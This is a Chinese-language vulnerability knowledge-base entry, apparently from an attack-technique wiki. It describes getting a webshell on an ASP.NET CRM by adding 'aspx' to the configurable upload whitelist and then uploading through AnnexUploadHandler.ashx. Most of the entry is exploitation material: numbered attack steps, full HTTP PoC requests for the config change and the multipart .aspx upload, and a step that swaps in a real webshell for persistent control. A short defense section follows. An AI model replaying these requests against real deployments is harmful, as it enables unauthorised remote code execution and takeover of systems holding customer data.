---
id: web-generic-file-upload-uploadfileexttype-config-aspx-ashx-webshell
title: 上传白名单存于可改配置：后台把 aspx 追加进 UploadFileExtType 后经 .ashx 上传处理程序写入 TempFile 目录拿 shell
type: scenario
domain: web
path: web/generic/file-upload
technique: configurable-upload-extension-whitelist-ashx-aspx-webshell
tags:
- web
- file-upload
- dotnet
- ashx
- aspx
- webshell
- whitelist
- system-config
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1128
  verified_at: '2026-12-13T07:12:42+08:00'
  notes: 已对照原文与图核对：AnnexUploadHandler.ashx按配置UploadFileExtType校验、SystemConfigIndex可追加aspx、落盘TempFile日期目录可执行；修正日期目录2024424
url: /docs/web/generic/file-upload/web-generic-file-upload-uploadfileexttype-config-aspx-ashx-webshell/
draft: false
kb_aliases:
- 扩展名白名单配置篡改
- UploadFileExtType 追加 aspx
- AnnexUploadHandler.ashx 上传
- SystemConfigIndex 白名单
- IHttpHandler aspx webshell
- TempFile 目录 aspx 执行
---

## 一句话结论

当上传接口的“允许扩展名”不是代码常量，而是从系统配置 `AnnexConfigInfo.UploadFileExtType` 读取时，拿到后台会话的攻击者可以先把 `aspx` 追加进该配置，再通过 `AnnexUploadHandler.ashx` 上传 `.aspx` 文件；处理程序按配置白名单放行并保存到 Web 可访问的 `TempFile/<日期>/<guid>.aspx`，访问即执行任意 ASP.NET 代码。

## 原理

- **上传处理程序**：`/Handlers/AnnexUploadHandler.ashx` 实现 `IHttpHandler, IRequiresSessionState`。`ProcessRequest` 先检查 `GraspCRMLoginUser.curloginUser == null`，未登录直接抛“请先登录系统…”，随后取 `request.Files[0]`，读取 `imgCompressWidth/imgCompressHeight/isTemp/isSynWeixin` 等表单字段。
- **白名单来自配置**：处理程序调用 `SystemConfigManager.Create(new AnnexConfigInfo())` 取系统配置，把其中的 `annexConfigInfo.UploadFileExtType` 和 `UploadFileMaxSize` 传给 `WebFileUtility.SaveFileStreamToDisk(postedFile.FileName.ToLower(), ..., annexConfigInfo.UploadFileExtType, ...)`。也就是说，扩展名校验的集合是数据库/配置里的可变数据，不是硬编码黑名单。
- **配置本身可被后台修改**：同一个系统的 `POST /SystemManage/SystemConfigIndex/` 保存企业信息与上传设置，表单里包含 `UploadFileExtType`。攻击者用管理员会话把原来的 `gif,png,jpg,...,docx` 末尾追加 `aspx`，即把危险扩展名合法化。
- **落盘路径 Web 可达**：保存后响应返回 `/TempFile/<日期>/<guid>.aspx`（示例日期目录 2024424，文件名为 GUID）。IIS 对该目录下的 `.aspx` 正常交给 ASP.NET 解析，`<%= "hacked!" %>` 一类内容直接执行，等价于 Web 权限命令执行。
- **为什么成立**：上传安全性完全依赖“配置正确”这一前提，而配置接口与上传接口属于同一信任域、都只要求登录；一旦会话到手（口令泄露、弱口令、未授权后台入口），就可以先改规则再上传，校验与危险操作之间没有不可变约束。

## 触发条件

- 上传处理程序的扩展名白名单来自可被后台/接口修改的系统配置。
- 后台存在保存该配置的接口（本例 `SystemManage/SystemConfigIndex`），且不限制危险扩展名。
- 上传目录位于 Web 根下、IIS 允许执行 .aspx，返回可预测或可回显的文件路径。
- 攻击者持有有效登录会话（管理员或任意可访问上述接口的账号）。

## 利用步骤

1. 登录后台（可由 SQL 注入还原管理员口令、弱口令或未授权后台入口获得会话）。
2. 提交系统配置保存请求，在完整配置表单中把 `UploadFileExtType` 末尾追加 `aspx`（保持其他字段与默认值一致，避免覆盖出错）。
3. 向 `/Handlers/AnnexUploadHandler.ashx` 发送 `multipart/form-data` 上传请求：文件字段名 `filename`、文件名 `1.aspx`，同时附带 `imgCompressWidth=100`、`imgCompressHeight=100`、`isTemp=false`、`isSynWeixin=false` 等必填字段。
4. 从响应中读取保存路径（`/TempFile/<日期>/<guid>.aspx`），GET 访问验证代码执行。
5. 将简易探测内容替换为实际 webshell/命令执行载荷，完成持久化控制。

## PoC

```http
POST /crm/SystemManage/SystemConfigIndex/ HTTP/1.1
Host: target
Cookie: ASP.NET_SessionId=<admin-session>
Content-Type: application/x-www-form-urlencoded

CorpName=1&...&UploadFileMaxSize=10240&UploadFileExtType=gif%2Cpng%2Cjpg%2C...%2Cdocx%2Caspx&...
```

```http
POST /crm/Handlers/AnnexUploadHandler.ashx HTTP/1.1
Host: target
Cookie: ASP.NET_SessionId=<admin-session>
Content-Type: multipart/form-data; boundary=8c762bd4e8b2ad796aee7d4bd1efba65

--8c762bd4e8b2ad796aee7d4bd1efba65
Content-Disposition: form-data; name="filename"; filename="1.aspx"

<%= "hacked!" %>
--8c762bd4e8b2ad796aee7d4bd1efba65
Content-Disposition: form-data; name="imgCompressWidth"; filename="imgCompressWidth"

100
--8c762bd4e8b2ad796aee7d4bd1efba65
Content-Disposition: form-data; name="imgCompressHeight"; filename="imgCompressHeight"

100
--8c762bd4e8b2ad796aee7d4bd1efba65
Content-Disposition: form-data; name="isTemp"; filename="isTemp"

false
--8c762bd4e8b2ad796aee7d4bd1efba65
Content-Disposition: form-data; name="isSynWeixin"; filename="isSynWeixin"

false
--8c762bd4e8b2ad796aee7d4bd1efba65--
```

响应返回 `.../TempFile/2024424/3401cf73-...-8baf55acc8fc.aspx`，访问该 URL 即输出 `hacked!`。

## 变体与关联

- 变体：若后台没有现成的白名单修改接口，但配置可由其他漏洞（越权、CSRF、配置注入）改写，同样成立；若上传目录被 IIS 配置为禁止脚本执行，则需配合解析漏洞或换目录穿越。
- 关联：前置的登录会话获取见 [[web-generic-sqli-json-data-name-where-error-injection-xor-password-decrypt]] 与 [[web-generic-auth-dotnet-openapi-prefix-admin-identity-missing-controller-filter]]。
- 关联：其他 .NET 上传绕过形态参见 [[web-generic-file-upload-dotnet-blacklist-only-asp-aspx]]、[[web-generic-file-upload-aspnet-avatar-extension-aspx-webshell]]。
- 边界：白名单硬编码、配置接口校验扩展名、上传目录禁止执行或文件改名不带扩展名时，该链需要其他原语。

## 检测与防御

- 扩展名白名单硬编码在代码中，配置层不允许添加可执行脚本扩展；上传目录设置 `IIS` 禁止执行脚本、单独域名/静态存储。
- 上传接口做内容类型与文件头校验，文件名随机化且不保留用户扩展名；返回路径不用于直接执行。
- 后台配置接口对 `UploadFileExtType` 做服务端白名单校验，并记录审计日志。
- 审计侧：检查 `IHttpHandler` 上传实现中扩展名参数的来源，追踪 `SystemConfigManager`/配置表是否可被低权限接口写入。
